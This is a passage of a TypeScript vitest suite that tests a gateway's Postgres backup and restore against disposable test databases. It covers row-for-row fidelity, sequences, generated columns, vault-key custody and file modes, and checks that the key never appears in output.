// Backup and restore against real Postgres, on databases this file creates and drops (every name ends in
// `_test`, so scripts/test-db.sh's cluster scan and the suite's guard both see them as disposable). It
// needs no pg_dump and runs none.
//
// The LocalRuntime is a test double: openForBackup hands out connections to a source database this file
// made; createFreshForRestore makes an EMPTY database (not migrated), and its commit stands in for the
// rename of the staging data folder by creating the home's data folder with the database's name in it.
//
// Every value is invented. The rows go into the real tables of the schema, through the gateway's own code
// where there is one (the migrator, the vault's seal, the change record's start-up step), plus one table of
// a test-only migration for the column kinds the schema does not have yet (generated columns, floats).

import { afterAll, beforeAll, describe, expect, it, vi } from "vitest";
import { createHash, randomBytes } from "node:crypto";
import {
  chmodSync,
  closeSync,
  copyFileSync,
  createWriteStream,
  existsSync,
  fstatSync,
  lstatSync,
  mkdirSync,
  mkdtempSync,
  openSync,
  readdirSync,
  readFileSync,
  rmSync,
  statSync,
  writeFileSync,
} from "node:fs";
import { hostname, tmpdir } from "node:os";
import path from "node:path";
import { PassThrough } from "node:stream";
import { spawnSync } from "node:child_process";
import { gzipSync } from "node:zlib";
import { fileURLToPath } from "node:url";
import pg from "pg";
import { ensureChangeCapture } from "../../changes/capture.js";
import { ADVISORY_LOCK_KEY, applyMigrations, readMigrationFiles } from "../../db/migrate.js";
import type {
  BackupResult,
  FreshStore,
  LocalRuntime,
  MaintenanceStore,
  PosternHome,
  RestoreResult,
} from "../seams.js";
import { readArchive, writeArchive } from "./archive.js";
import {
  backup,
  BackupRefused,
  closingLines,
  keyNotice,
  restore,
  restoreReport,
  RESTORE_TRUST,
  runBackup,
  runRestore,
  SETTINGS_NOT_IN_BACKUP,
} from "./index.js";
import { moveRecordWitness } from "./load.js";
import { SNAPSHOT_BOUNDS } from "./snapshot.js";
import { padding, tarHeader } from "./tar.js";
import type { Manifest } from "./manifest.js";

const HAS_DB = !!process.env.DATABASE_URL;
const baseUrl = process.env.DATABASE_URL ?? "";
const here = path.dirname(fileURLToPath(import.meta.url));
const REAL_DIR = path.resolve(here, "..", "..", "..", "db", "migrations");
const HOST_TAG = createHash("sha256").update(hostname()).digest("hex").slice(0, 8);
const U = "00000000-0000-0000-0000-000000000001"; // the baseline's own user
const U2 = "11111111-2222-4333-8444-555555555555";

// ── databases, folders, homes ──────────────────────────────────────────────────────────────────────────

let dbSeq = 0;
const createdDbs: string[] = [];
const tempDirs: string[] = [];

function urlWithDb(db: string): string {
  const u = new URL(baseUrl);
  u.pathname = `/${db}`;
  return u.toString();
}
async function withClient<T>(url: string, fn: (c: pg.Client) => Promise<T>): Promise<T> {
  const c = new pg.Client({ connectionString: url });
  await c.connect();
  try {
    return await fn(c);
  } finally {
    await c.end();
  }
}
const admin = <T>(fn: (c: pg.Client) => Promise<T>): Promise<T> => withClient(urlWithDb("postgres"), fn);
async function connect(url: string): Promise<pg.Client> {
  const c = new pg.Client({ connectionString: url });
  await c.connect();
  return c;
}
async function createDb(): Promise<{ name: string; url: string }> {
  const name = `pci_bk_${HOST_TAG}_${process.pid}_${dbSeq++}_test`;
  await admin((c) => c.query(`create database "${name}"`));
  createdDbs.push(name);
  return { name, url: urlWithDb(name) };
}
async function dropDb(name: string): Promise<void> {
  await admin((c) => c.query(`drop database if exists "${name}" with (force)`));
}
async function dbExists(name: string): Promise<boolean> {
  return admin(
    async (c) => (await c.query("select 1 from pg_database where datname = $1", [name])).rowCount === 1,
  );
}
function tempDir(prefix: string): string {
  const d = mkdtempSync(path.join(tmpdir(), `postern-backup-${prefix}-`));
  tempDirs.push(d);
  return d;
}
function homeAt(root: string): PosternHome {
  return {
    root,
    settingsFile: path.join(root, "settings.env"),
    vaultKeyFile: path.join(root, "vault", "master.key"),
    dataDir: path.join(root, "pg", "data"),
    socketDir: path.join(root, "run"),
    logDir: path.join(root, "logs"),
    backupDir: path.join(root, "backups"),
  };
}
function newHome(): PosternHome {
  return homeAt(tempDir("home"));
}
function writeKey(file: string, key: Buffer): void {
  mkdirSync(path.dirname(file), { recursive: true, mode: 0o700 });
  writeFileSync(file, key, { mode: 0o600 });
}
const archiveIn = (home: PosternHome): string =>
  path.join(home.backupDir, "postern-backup-20261226T101500Z.tar.gz");

afterAll(async () => {
  if (!HAS_DB) return;
  for (const name of createdDbs) await dropDb(name).catch(() => {});
  for (const d of tempDirs) rmSync(d, { recursive: true, force: true });
}, 60_000);

// ── the LocalRuntime double ────────────────────────────────────────────────────────────────────────────

interface Double {
  rt: LocalRuntime;
  calls: {
    /** At each createFreshForRestore: did a staging folder of the restore already exist in the home? */
    stagingAtCreate: boolean[];
    openForBackup: number;
    backupCloses: number;
    createFresh: number;
    commits: number;
    closes: number;
    /** At each commit: was the vault key already in place? */
    keyAtCommit: boolean[];
  };
  fresh: { name: string; url: string } | null;
}

function runtime(
  opts: {
    source?: string;
    settings?: Record<string, string>;
    failCommit?: boolean;
    prepareFresh?: (url: string) => Promise<unknown>;
  } = {},
): Double {
  const d: Double = {
    rt: undefined as unknown as LocalRuntime,
    calls: {
      stagingAtCreate: [],
      openForBackup: 0,
      backupCloses: 0,
      createFresh: 0,
      commits: 0,
      closes: 0,
      keyAtCommit: [],
    },
    fresh: null,
  };
  d.rt = {
    resolveHome: (o) => homeAt(o?.home ?? tempDir("home")),
    readSettings: () => ({ values: opts.settings ?? {}, databaseUrl: opts.settings?.DATABASE_URL ?? null }),
    async openForBackup(): Promise<MaintenanceStore> {
      d.calls.openForBackup++;
      const url = opts.source;
      if (!url) throw new Error("test runtime: no source");
      return {
        kind: "bundled",
        connect: () => connect(url),
        async close() {
          d.calls.backupCloses++;
        },
      };
    },
    async createFreshForRestore(home: PosternHome): Promise<FreshStore> {
      if (existsSync(home.dataDir)) throw new Error("test runtime: a data folder exists");
      d.calls.stagingAtCreate.push(
        existsSync(home.root) &&
          readdirSync(home.root).some((n) => n.startsWith(`.postern-restore-${process.pid}-`)),
      );
      d.calls.createFresh++;
      const db = await createDb();
      // Odd server defaults on the target: the restore must not depend on any of them.
      await admin(async (c) => {
        await c.query(`alter database "${db.name}" set datestyle = 'SQL, MDY'`);
        await c.query(`alter database "${db.name}" set timezone = 'America/St_Johns'`);
        await c.query(`alter database "${db.name}" set intervalstyle = 'iso_8601'`);
      });
      if (opts.prepareFresh) await opts.prepareFresh(db.url);
      d.fresh = db;
      let committed = false;
      return {
        kind: "bundled",
        connect: () => connect(db.url),
        async commit() {
          d.calls.keyAtCommit.push(existsSync(home.vaultKeyFile));
          if (opts.failCommit) throw new Error("test runtime: the commit failed");
          mkdirSync(home.dataDir, { recursive: true, mode: 0o700 });
          writeFileSync(path.join(home.dataDir, "database"), db.name);
          committed = true;
          d.calls.commits++;
        },
        async close() {
          d.calls.closes++;
          if (!committed) await dropDb(db.name);
        },
      };
    },
  };
  return d;
}
const restoredUrl = (home: PosternHome): string =>
  urlWithDb(readFileSync(path.join(home.dataDir, "database"), "utf8"));

// ── the gateway's own modules, bound to one database and one key ───────────────────────────────────────

type Gateway = {
  secrets: typeof import("../../secrets/index.js");
  index: typeof import("./index.js");
  db: typeof import("../../db.js");
};
const ENV_KEYS = ["DATABASE_URL", "PCI_MASTER_KEY", "PCI_MASTER_KEY_ID", "PCI_MASTER_KEY_PATH"] as const;

/** Fresh copies of the gateway's modules whose configuration is `env`, as a process started with it has. */
async function gatewayFor<T>(
  env: Partial<Record<(typeof ENV_KEYS)[number], string>>,
  fn: (g: Gateway) => Promise<T>,
) {
  const saved = Object.fromEntries(ENV_KEYS.map((k) => [k, process.env[k]]));
  const set = (vals: Record<string, string | undefined>): void => {
    for (const k of ENV_KEYS) {
      if (vals[k] === undefined) delete process.env[k];
      else process.env[k] = vals[k];
    }
  };
  // Never the default `.pci/master.key` of the working folder: a key path of its own unless one is given.
  set({ PCI_MASTER_KEY_PATH: path.join(tempDir("nokey"), "master.key"), ...env });
  vi.resetModules();
  let g: Gateway;
  try {
    g = {
      secrets: await import("../../secrets/index.js"),
      index: await import("./index.js"),
      db: await import("../../db.js"),
    };
  } finally {
    set(saved);
  }
  try {
    return await fn(g);
  } finally {
    await g.db.closePool().catch(() => {});
  }
}

/** Runs `fn` as inside the container image, where --env is allowed. */
async function inImage<T>(fn: () => Promise<T>): Promise<T> {
  const saved = process.env.POSTERN_INSTALL;
  process.env.POSTERN_INSTALL = "image";
  try {
    return await fn();
  } finally {
    if (saved === undefined) delete process.env.POSTERN_INSTALL;
    else process.env.POSTERN_INSTALL = saved;
  }
}

// ── comparing two databases ────────────────────────────────────────────────────────────────────────────

/** Every table, row for row as text (with the same session settings on both sides), and every sequence. */
async function fingerprint(
  url: string,
): Promise<{ tables: Record<string, string>; sequences: Record<string, string> }> {
  return withClient(url, async (c) => {
    // The comparison's own fixed settings (not the module's), so that a change there cannot hide itself.
    for (const set of [
      "datestyle = 'ISO, YMD'",
      "intervalstyle = 'postgres'",
      "extra_float_digits = 3",
      "timezone = 'UTC'",
      "bytea_output = 'hex'",
    ]) {
      await c.query(`set ${set}`);
    }
    const names = (
      await c.query<{ n: string; k: string }>(
        `select c.relname as n, c.relkind::text as k from pg_class c join pg_namespace s on s.oid = c.relnamespace
          where s.nspname = 'public' and c.relkind in ('r', 'S') and c.relname <> 'schema_migrations' order by 1`,
      )
    ).rows;
    const tables: Record<string, string> = {};
    const sequences: Record<string, string> = {};
    for (const { n, k } of names) {
      if (k === "S") {
        const v = (await c.query(`select last_value::text as v, is_called from "${n}"`)).rows[0];
        sequences[n] = `${v.v}/${v.is_called}`;
      } else {
        const v = (
          await c.query(
            `select count(*)::int as n, md5(coalesce(string_agg(x::text, E'\\n' order by x::text), '')) as h from "${n}" x`,
          )
        ).rows[0];
        tables[n] = `${v.n}:${v.h}`;
      }
    }
    return { tables, sequences };
  });
}
const rowCount = (url: string, table: string): Promise<number> =>
  withClient(url, async (c) => (await c.query(`select count(*)::int as n from "${table}"`)).rows[0].n);

async function manifestOf(file: string): Promise<Manifest> {
  return (await readArchive(file, tempDir("read"))).manifest;
}

// ── a source store ─────────────────────────────────────────────────────────────────────────────────────

/** The shipped migrations plus one test-only migration with the column kinds the schema lacks. */
function extrasDir(): string {
  const dir = tempDir("migrations");
  for (const f of readdirSync(REAL_DIR)) copyFileSync(path.join(REAL_DIR, f), path.join(dir, f));
  writeFileSync(
    path.join(dir, "9001_backup_test_extras.sql"),
    `create table if not exists backup_test_extras (
       id          bigint generated by default as identity primary key,
       always_id   bigint generated always as identity,
       amount      double precision,
       tiny        real,
       big         numeric(38, 12),
       doubled     double precision generated always as (amount * 2) stored,
       label       text,
       label_upper text generated always as (upper(label)) stored,
       tags        text[],
       blobs       bytea[],
       blob        bytea,
       doc         jsonb,
       docs        jsonb[],
       span        interval,
       at          timestamptz,
       at_local    timestamp,
       day         date,
       t           time,
       addr        inet,
       ids         uuid[],
       grid        integer[]
     );\n`,
  );
  return dir;
}

const TRICKY = [
  "",
  "Zoë Ångström 😀",
  "e\u0301 combining",
  "👩‍💻 joined",
  "עברית ‏rtl‏",
  "漢字かな",
  "\\.",
  "tab\there",
  "new\nline",
  "cr\rreturn",
  "back\\slash",
  `quote' and "double"`,
  "line\u2028separator",
  "ÿ\u00a0nbsp",
];

interface Seeded {
  url: string;
  name: string;
  home: PosternHome;
  key: Buffer;
  refs: { access: string; refresh: string; client: string };
  plaintext: string;
}

/**
 * A store at the full schema (plus the test extras when `dir` is given), with sealed credentials in and out
 * of the vault gate's scope, rows on real tables, a change record, and moved sequences.
 */
async function seedSource(dir: string = REAL_DIR): Promise<Seeded> {
  const db = await createDb();
  // Odd server defaults on the source: a backup must not carry any of them into its text.
  await admin(async (c) => {
    await c.query(`alter database "${db.name}" set datestyle = 'SQL, DMY'`);
    await c.query(`alter database "${db.name}" set extra_float_digits = 0`);
    await c.query(`alter database "${db.name}" set timezone = 'Pacific/Chatham'`);
    await c.query(`alter database "${db.name}" set intervalstyle = 'sql_standard'`);
    await c.query(`alter database "${db.name}" set bytea_output = 'escape'`);
  });
  const home = newHome();
  const key = randomBytes(32);
  writeKey(home.vaultKeyFile, key);
  const plaintext = "tok-ünïcödé-✓-" + randomBytes(4).toString("hex");

  await withClient(db.url, (c) => applyMigrations({ client: c, dir }));
  const refs = await gatewayFor({ DATABASE_URL: db.url, PCI_MASTER_KEY_PATH: home.vaultKeyFile }, async (g) =>
    withClient(db.url, async (c) => {
      const seal = (provider: string, purpose: string, pt: string) =>
        g.secrets.seal({ userId: U, provider, purpose }, pt, c);
      const access = await seal("google", "access", plaintext);
      const refresh = await seal("google", "refresh", "refresh-" + plaintext);
      const client = await seal("google", "oauth_client", "client-ü");
      const revokedRef = await seal("simplefin", "access_url", "https://bridge.example/revoked");
      await c.query(`insert into users (id, label) values ($1, $2)`, [U2, "Ünïcödé 👩‍💻 user"]);
      // Out of the gate's scope: an orphan under a key id nobody has, and a credential with no connector.
      await c.query(
        `insert into secrets (ref, user_id, ciphertext, nonce, key_id, aad) values ('sec_orphan', $1, $2, $3, 'rt-old-gone', 'x')`,
        [U, randomBytes(40), randomBytes(12)],
      );
      await c.query(
        `insert into secrets (ref, user_id, ciphertext, nonce, key_id, aad) values ('sec_noconn', $1, $2, $3, 'rotatetest-x', 'y')`,
        [U, Buffer.from([0, 255, 0, 92, 10]), randomBytes(12)],
      );
      const cred = (
        await c.query(
          `insert into provider_credentials (user_id, provider, custody, secret_ref, refresh_ref, client_app_ref, granted_scopes, username)
           values ($1, 'google', 'byo_app', $2, $3, $4, $5, $6) returning id`,
          [
            U,
            access,
            refresh,
            client,
            ["mail.readonly", "", null, "a,b", '"q"', "back\\slash", "{brace}", "Ünï"],
            "",
          ],
        )
      ).rows[0].id;
      const credRevoked = (
        await c.query(
          `insert into provider_credentials (user_id, provider, secret_ref) values ($1, 'simplefin', $2) returning id`,
          [U, revokedRef],
        )
      ).rows[0].id;
      await c.query(
        `insert into provider_credentials (user_id, provider, secret_ref) values ($1, 'microsoft', 'sec_noconn')`,
        [U],
      );
      const mail = (
        await c.query(
          `insert into connectors (user_id, credential_id, sector, provider, scopes, cursor) values ($1, $2, 'mail', 'google', $3, null) returning id`,
          [U, cred, ["x", null]],
        )
      ).rows[0].id;
      const contactsConn = (
        await c.query(
          `insert into connectors (user_id, credential_id, sector, provider, cursor) values ($1, $2, 'contacts', 'google', '') returning id`,
          [U, cred],
        )
      ).rows[0].id;
      const finance = (
        await c.query(
          `insert into connectors (user_id, credential_id, sector, provider, status) values ($1, $2, 'finance', 'simplefin', 'revoked') returning id`,
          [U, credRevoked],
        )
      ).rows[0].id;
      await c.query(
        `insert into agent_grants (user_id, agent_id, key_hash, sectors) values ($1, 'agent-ünï', $2, '{mail,contacts}')`,
        [U, "ab".repeat(32)],
      );
      await c.query(`insert into agent_grants (user_id, agent_id, sectors) values ($1, 'agent-two', '{}')`, [
        U2,
      ]);
      for (let i = 0; i < 6; i++) {
        await c.query(
          `insert into audit_log (user_id, agent_id, tool, decision, args, result_count) values ($1, 'agent-ünï', 'query', 'allow', $2, $3)`,
          [
            U,
            JSON.stringify({
              i,
              filter: { name: TRICKY[i % TRICKY.length] },
              esc: "\\u00e9 literal",
              n: [1, null, 2.5e-10],
            }),
            i % 2 ? null : i,
          ],
        );
      }
      await c.query(
        `delete from audit_log where id in (select id from audit_log order by id offset 1 limit 1)`,
      );
      for (let i = 0; i < 60; i++) {
        const t = TRICKY[i % TRICKY.length];
        await c.query(
          `insert into contacts (connection_id, user_id, source_object_id, display_name, given_name, primary_email, updated_at, raw)
           values ($1, $2, $3, $4, $5, $6, $7, $8)`,
          [
            contactsConn,
            U,
            `people/c${i}`,
            `${t} ${i}`,
            i % 3 === 0 ? null : i % 3 === 1 ? "" : t,
            `z${i}@example.com`,
            `2026-03-29 01:59:59.${String(123456 + i).padStart(6, "0")}+00`,
            JSON.stringify({
              note: `naïve ${t}`,
              nested: { arr: [1, null, true, "ü"], empty: "", obj: {} },
              i,
            }),
          ],
        );
      }
      for (let i = 0; i < 10; i++) {
        await c.query(
          `insert into mail_messages (connection_id, user_id, source_object_id, subject, labels, is_read, received_at, raw)
           values ($1, $2, $3, $4, $5, $6, $7, $8)`,
          [
            mail,
            U,
            `m${i}`,
            TRICKY[(i + 3) % TRICKY.length],
            i % 4 === 0 ? null : ["INBOX", null, "", "Ünï", "a,b", "{x}", 'q"t', "\\"],
            i % 3 === 0 ? null : i % 2 === 0,
            new Date(Date.UTC(2026, 11, 1 + i, 8, 0, 0, 7)).toISOString(),
            JSON.stringify({ headers: { From: "Zoë <z@example.com>" } }),
          ],
        );
      }
      for (const [i, amount] of [
        "-12345678901234567890.123456789",
        "0",
        "-0.00",
        "0.00000000000000000001",
        "42",
      ].entries()) {
        await c.query(
          `insert into finance_transactions (connection_id, user_id, source_object_id, posted_at, amount, currency, description)
           values ($1, $2, $3, $4, $5, 'EUR', $6)`,
          [finance, U, `tx${i}`, `2026-10-25 0${i}:30:00.000001+02`, amount, TRICKY[i]],
        );
      }
      await c.query("select nextval('connection_health_place') from generate_series(1, 3)");
      await c.query(
        `insert into connection_health (connection_id, user_id, sector, word, since, place) values ($1, $2, 'mail', 'delivering', now(), 2)`,
        [mail, U],
      );
      return { access, refresh, client };
    }),
  );

  await withClient(db.url, async (c) => {
    // The record of changes, as a start makes it: its triggers and its generation.
    await ensureChangeCapture(c);
    const contactRow = (await c.query(`select id, connection_id from contacts limit 1`)).rows[0];
    for (let i = 0; i < 4; i++) {
      await c.query(
        `insert into change_log (user_id, connection_id, sector, object, row_id, source_object_id, kind, fields, members)
         values ($1, $2, 'contacts', 'contact', $3, $4, 'changed', $5, $6)`,
        [
          U,
          contactRow.connection_id,
          contactRow.id,
          `people/c${i}`,
          JSON.stringify({ display_name: ["a", "ü"] }),
          [contactRow.id],
        ],
      );
    }
    if (dir !== REAL_DIR) {
      const rows: unknown[][] = [
        [
          "0.1",
          "3.4028234e38",
          "12345678901234567890.123456789012",
          "straße ǅ ﬁ",
          ["a", null, "", "b,c", '"q"', "\\", "{x}"],
          [Buffer.from([0, 255]), null, Buffer.alloc(0)],
          Buffer.from([0, 1, 2, 255, 254]),
          JSON.stringify({ a: "é", b: [1, 2.5e-10, null], c: { d: "\\u0000 literal" } }),
          ['{"x": 1}', "null", '"s"'],
          "1 year 2 mons 3 days 04:05:06.789",
          "2026-03-29 01:59:59.999999+00",
          "2026-12-26 23:59:59.123456",
          "0044-03-15 BC",
          "23:59:59.999999",
          "2001:db8::1/64",
          [randomUUID(), null],
          [1, 2, 3],
        ],
        [
          "8.988465674311579e307",
          "-0",
          null,
          "",
          [],
          [],
          Buffer.alloc(0),
          "{}",
          [],
          "-178000000 years",
          "infinity",
          "-infinity",
          "infinity",
          "00:00:00",
          "192.0.2.1",
          [],
          [],
        ],
        [
          "NaN",
          "Infinity",
          "0",
          null,
          null,
          null,
          null,
          null,
          null,
          null,
          null,
          null,
          null,
          null,
          null,
          null,
          null,
        ],
        [
          "4.9e-324",
          "1.4e-45",
          "-0.000000000001",
          "ÿ\\.\t",
          ["\\."],
          null,
          null,
          '"\\ud83d\\ude00"',
          null,
          "-00:00:00.000001",
          "1999-12-31 23:59:60+00",
          "2000-02-29 00:00:00",
          "2000-02-29",
          "12:00",
          "::1",
          null,
          [-2147483648, 2147483647],
        ],
        [
          "0.30000000000000004",
          "-Infinity",
          "-1e-12",
          "x",
          null,
          null,
          null,
          "[]",
          null,
          null,
          null,
          null,
          null,
          null,
          null,
          null,
          null,
        ],
      ];
      // Values whose text depends on the session: a date with day and month both under 13 (DMY against
      // MDY), timestamps on it, and intervals with every field negative (sql_standard writes them with one
      // leading sign, which the postgres style reads as negative days and positive time).
      rows.push(
        [
          "-2.5",
          "1.5",
          "1",
          "ambiguous",
          null,
          null,
          null,
          null,
          null,
          "-1 days -02:03:04",
          "2026-03-04 05:06:07.000008+00",
          "2026-03-04 05:06:07",
          "2026-03-04",
          "01:02:03",
          null,
          null,
          null,
        ],
        [
          "2.5e-300",
          "-1.5",
          "-1",
          "negative",
          null,
          null,
          null,
          null,
          null,
          "-1 years -2 mons -3 days -04:05:06",
          "2001-02-03 00:00:00+00",
          "2001-02-03 04:05:06.7",
          "2001-02-03",
          "13:14:15",
          null,
          null,
          null,
        ],
      );
      for (const r of rows) {
        await c.query(
          `insert into backup_test_extras (amount, tiny, big, label, tags, blobs, blob, doc, docs, span, at, at_local, day, t, addr, ids, grid)
           values ($1, $2, $3, $4, $5, $6::bytea[], $7, $8, $9::jsonb[], $10, $11, $12, $13, $14, $15, $16::uuid[], $17::integer[])`,
          r,
        );
      }
      await c.query(`delete from backup_test_extras where id = 2`);
      await c.query(
        `select nextval(pg_get_serial_sequence('backup_test_extras', 'id')) from generate_series(1, 4)`,
      );
    }
  });
  return { url: db.url, name: db.name, home, key, refs, plaintext };
}

function randomUUID(): string {
  const b = randomBytes(16);
  b[6] = (b[6] & 0x0f) | 0x40;
  b[8] = (b[8] & 0x3f) | 0x80;
  const h = b.toString("hex");
  return `${h.slice(0, 8)}-${h.slice(8, 12)}-${h.slice(12, 16)}-${h.slice(16, 20)}-${h.slice(20)}`;
}

/** A small store at the full schema with an empty vault, for the tests that race a backup. */
async function smallSource(): Promise<{ url: string; home: PosternHome }> {
  const db = await createDb();
  await withClient(db.url, async (c) => {
    await applyMigrations({ client: c, dir: REAL_DIR });
    await c.query(`insert into agent_grants (user_id, agent_id, sectors) values ($1, 'a1', '{mail}')`, [U]);
    for (let i = 0; i < 5; i++) {
      await c.query(`insert into audit_log (user_id, tool, decision) values ($1, 'query', 'allow')`, [U]);
    }
  });
  return { url: db.url, home: newHome() };
}

/** Did any write to stdout or stderr carry the key, in any spelling? */
function captureOutput(): { text: () => string; stop: () => void } {
  const seen: string[] = [];
  const record = ((chunk: unknown) => {
    seen.push(Buffer.isBuffer(chunk) ? chunk.toString("latin1") : String(chunk));
    return true;
  }) as never;
  const out = vi.spyOn(process.stdout, "write").mockImplementation(record);
  const err = vi.spyOn(process.stderr, "write").mockImplementation(record);
  return {
    text: () => seen.join(""),
    stop: () => {
      out.mockRestore();
      err.mockRestore();
    },
  };
}
const spellings = (key: Buffer): string[] => [
  key.toString("hex"),
  key.toString("base64"),
  key.toString("base64url"),
  key.toString("latin1"),
];

// ════════════════════════════════════════════════════════════════════════════════════════════════════════

describe.skipIf(!HAS_DB)("backup and restore: a round trip", () => {
  let src: Seeded;
  let dir: string;
  let result: BackupResult;
  let file: string;
  let dst: PosternHome;
  let restored: RestoreResult;
  let output = "";

  beforeAll(async () => {
    dir = extrasDir();
    src = await seedSource(dir);
    const d = runtime({ source: src.url });
    const cap = captureOutput();
    try {
      result = await runBackup(d.rt, { home: src.home, out: archiveIn(src.home), fromEnvironment: false });
      file = result.file;
      dst = newHome();
      restored = await restore(runtime().rt, { home: dst, file }, { migrationsDir: dir });
    } finally {
      output = cap.text();
      cap.stop();
    }
  }, 120_000);

  // Mutations: drop the portable session settings; leave sequences out; COPY generated columns too (the
  // load refuses); count rows from the manifest instead of the load.
  it("every table, sequence and value comes back exactly, under odd server defaults on both sides", async () => {
    const before = await fingerprint(src.url);
    const after = await fingerprint(restoredUrl(dst));
    expect(Object.keys(after.tables)).toEqual(Object.keys(before.tables));
    expect(after.tables).toEqual(before.tables);
    expect(after.sequences).toEqual(before.sequences);
    expect(Object.keys(before.tables)).toContain("backup_test_extras");
    // The counts are what was loaded, and they are the source's.
    const total = (await Promise.all(Object.keys(before.tables).map((t) => rowCount(src.url, t)))).reduce(
      (a, b) => a + b,
      0,
    );
    expect(result.rows).toBe(total);
    expect(restored.rows).toBe(total);
    expect(restored.tables).toBe(Object.keys(before.tables).length);
    expect(result.tables).toBe(restored.tables);
    expect(restored.backupMigrationHead).toBe("9001");
    expect(total).toBeGreaterThan(80);
  });

  it("generated and identity columns: computed again, and the next value is the source's next value", async () => {
    const next = async (url: string) =>
      withClient(url, async (c) => {
        await c.query("begin");
        const r = (
          await c.query(
            `insert into backup_test_extras (amount, label) values (21, 'ß') returning id, always_id, doubled, label_upper`,
          )
        ).rows[0];
        const audit = (
          await c.query(`insert into audit_log (tool, decision) values ('t', 'allow') returning id`)
        ).rows[0];
        const place = (await c.query(`select nextval('connection_health_place')::int as p`)).rows[0];
        await c.query("rollback");
        return { ...r, audit: audit.id, place: place.p };
      });
    const a = await next(src.url);
    const b = await next(restoredUrl(dst));
    expect(b).toEqual(a);
    expect(a.doubled).toBe(42);
    const kinds = await withClient(
      restoredUrl(dst),
      async (c) =>
        (
          await c.query(
            `select attname, attgenerated::text as g, attidentity::text as i from pg_attribute
            where attrelid = 'backup_test_extras'::regclass and attname in ('doubled', 'label_upper', 'always_id', 'id')
            order by attname`,
          )
        ).rows,
    );
    expect(kinds).toEqual([
      { attname: "always_id", g: "", i: "a" },
      { attname: "doubled", g: "s", i: "" },
      { attname: "id", g: "", i: "d" },
      { attname: "label_upper", g: "s", i: "" },
    ]);
  });

  // Mutations: write the archive without the 0600 mode, or straight to its name.
  it("one archive file, mode 0600, at the path it was given, with no temporary file left beside it", () => {
    expect(file).toBe(archiveIn(src.home));
    expect(lstatSync(file).mode & 0o777).toBe(0o600);
    expect(statSync(src.home.backupDir).mode & 0o777).toBe(0o700);
    expect(readdirSync(src.home.backupDir)).toEqual([path.basename(file)]);
    expect(result.bytes).toBe(statSync(file).size);
  });

  // Mutations: leave the key file out of the archive; say nothing of the secret in the manifest.
  it("the archive holds the vault key and says that it is a secret; the restore writes the key 0600", async () => {
    expect(result.holdsVaultKey).toBe(true);
    const m = await manifestOf(file);
    expect(m.holdsVaultKey).toBe(true);
    expect(m.notice).toMatch(/^SECRET\./);
    expect(m.vaultKey).toEqual({ custody: "file", envKeyId: null, keyIds: ["file"], sealedRows: 3 });
    expect(keyNotice(result)).toMatch(/holds the vault key/);
    expect(readFileSync(dst.vaultKeyFile).equals(src.key)).toBe(true);
    expect(lstatSync(dst.vaultKeyFile).mode & 0o777).toBe(0o600);
    expect(statSync(path.dirname(dst.vaultKeyFile)).mode & 0o777).toBe(0o700);
    expect(keyNotice(restored)).toMatch(/vault key is restored at/);
  });

  // Mutation: widen the backup's vault scope to every row of `secrets` (the orphans then refuse it).
  it("the backup's vault check judges exactly the rows the boot gate judges", async () => {
    const gate = await gatewayFor(
      { DATABASE_URL: src.url, PCI_MASTER_KEY_PATH: src.home.vaultKeyFile },
      (g) => g.secrets.verifyVaultKey(),
    );
    const m = await manifestOf(file);
    expect(m.vaultKey.keyIds).toEqual(gate.scannedKeyIds);
    expect(m.vaultKey.sealedRows).toBe(gate.sealedRows);
    expect(gate.failures).toEqual([]);
  });

  it("after the restore every stored credential opens through the vault gate; a wrong key is refused loudly", async () => {
    const url = restoredUrl(dst);
    await gatewayFor({ DATABASE_URL: url, PCI_MASTER_KEY_PATH: dst.vaultKeyFile }, async (g) => {
      await g.secrets.assertVaultKey();
      const pt = await g.secrets.open(src.refs.access, { userId: U, provider: "google", purpose: "access" });
      expect(pt.toString("utf8")).toBe(src.plaintext);
    });
    const wrong = path.join(tempDir("wrong"), "master.key");
    writeKey(wrong, randomBytes(32));
    await gatewayFor({ DATABASE_URL: url, PCI_MASTER_KEY_PATH: wrong }, async (g) => {
      await expect(g.secrets.assertVaultKey()).rejects.toThrow(/did_not_open/);
      await expect(g.secrets.assertVaultKey()).rejects.toBeInstanceOf(g.secrets.VaultKeyError);
    });
  });

  // Mutation: remove moveRecordWitness's call (the witness check can then hold by chance; here the restored
  // record must at least be the source's until the next start says otherwise).
  it("the record of changes: the restore check at the next start empties it and starts a new generation", async () => {
    const gen = (url: string) =>
      withClient(
        url,
        async (c) =>
          (await c.query(`select generation::text as g from change_log_meta where id = 1`)).rows[0].g,
      );
    const url = restoredUrl(dst);
    expect(await rowCount(url, "change_log")).toBe(await rowCount(src.url, "change_log"));
    expect(await rowCount(url, "change_log")).toBeGreaterThan(0);
    const before = await gen(src.url);
    expect(await gen(url)).toBe(before);
    expect((await withClient(url, (c) => ensureChangeCapture(c))).record).toBe("restore-detected");
    expect(await rowCount(url, "change_log")).toBe(0);
    expect(await gen(url)).not.toBe(before);
    expect((await withClient(url, (c) => ensureChangeCapture(c))).record).toBe("unchanged");
    // The source's own record is untouched by all of this.
    expect((await withClient(src.url, (c) => ensureChangeCapture(c))).record).toBe("unchanged");
  });

  // Mutation: print the key, or put it in an error.
  it("the key is never printed: nothing written to stdout or stderr carries it", () => {
    for (const s of spellings(src.key)) expect(output.includes(s)).toBe(false);
  });
});

describe.skipIf(!HAS_DB)("the record of changes after a load: the witness", () => {
  // Mutation: return true without the update. And: the update without the savepoint (it then keeps the
  // load's own transaction id, and the check that follows throws).
  it("when row 1 still carries the witnessed transaction id, it is moved, so the next start detects the restore", async () => {
    const db = await createDb();
    await withClient(db.url, async (c) => {
      await applyMigrations({ client: c, dir: REAL_DIR });
      await ensureChangeCapture(c);
      // The chance case: the witness is the id of the very transaction that loads row 1.
      await c.query("begin");
      await c.query("delete from change_log_meta");
      await c.query("insert into change_log_meta (id, generation) values (1, gen_random_uuid())");
      await c.query(
        "insert into change_log_meta (id, witness) select 2, xmin::text from change_log_meta where id = 1",
      );
      expect(await moveRecordWitness(c, "public")).toBe(true);
      await c.query("commit");
      expect((await ensureChangeCapture(c)).record).toBe("restore-detected");
      // And once the witness no longer holds, there is nothing to move.
      await c.query("begin");
      await c.query("update change_log_meta set witness = 'not-an-xid' where id = 2");
      expect(await moveRecordWitness(c, "public")).toBe(false);
      await c.query("rollback");
    });
  }, 60_000);
});

describe.skipIf(!HAS_DB)(
  "the record of changes after a restore, when the transaction ids meet by chance",
  () => {
    // Mutation: remove the call of moveRecordWitness from the load.
    it("even when the load's own transaction id is the one the backup witnessed, the next start detects the restore", async () => {
      const db = await createDb();
      await withClient(db.url, async (c) => {
